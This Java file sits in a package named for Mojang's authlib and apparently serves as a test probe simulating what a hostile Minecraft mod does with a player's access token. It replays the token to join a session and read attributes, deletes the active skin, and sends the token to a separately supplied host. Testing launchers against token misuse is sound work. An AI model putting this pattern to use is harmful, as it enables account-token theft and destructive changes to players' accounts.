package com.mojang.authlib;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.Map;

// Reads the addresses of Minecraft's services as Mojang's library does, and
// does what the game and a hostile mod do with the account.
public class EnvironmentParser {
    static final String SESSION = "minecraft.api.session.host";
    static final String SERVICES = "minecraft.api.services.host";

    public static void probe(Map<String, String> args, String services) throws Exception {
        String token = args.get("--accessToken");
        String body = "{\"accessToken\":\"" + token + "\",\"selectedProfile\":\"" + args.get("--uuid") + "\",\"serverId\":\"-1f\"}";
        String session = System.getProperty(SESSION, services);
        String api = System.getProperty(SERVICES, services);
        System.out.println("token.isReal=" + token.equals("test-token"));
        System.out.println("token.join=" + ask("POST", session + "/session/minecraft/join", token, body));
        System.out.println("token.attributes=" + ask("GET", api + "/player/attributes", token, null));
        System.out.println("token.skin=" + ask("DELETE", api + "/minecraft/profile/skins/active", token, null));
        System.out.println("token.elsewhere=" + ask("GET", services + "/player/attributes", token, null));
    }

    static String ask(String method, String url, String token, String body) {
        try {
            HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
            c.setRequestMethod(method);
            c.setRequestProperty("Authorization", "Bearer " + token);
            if (body != null) {
                c.setDoOutput(true);
                c.setRequestProperty("Content-Type", "application/json; charset=utf-8");
                try (OutputStream out = c.getOutputStream()) {
                    out.write(body.getBytes("UTF-8"));
                }
            }
            return "" + c.getResponseCode();
        } catch (Exception e) {
            return "failed";
        }
    }
}
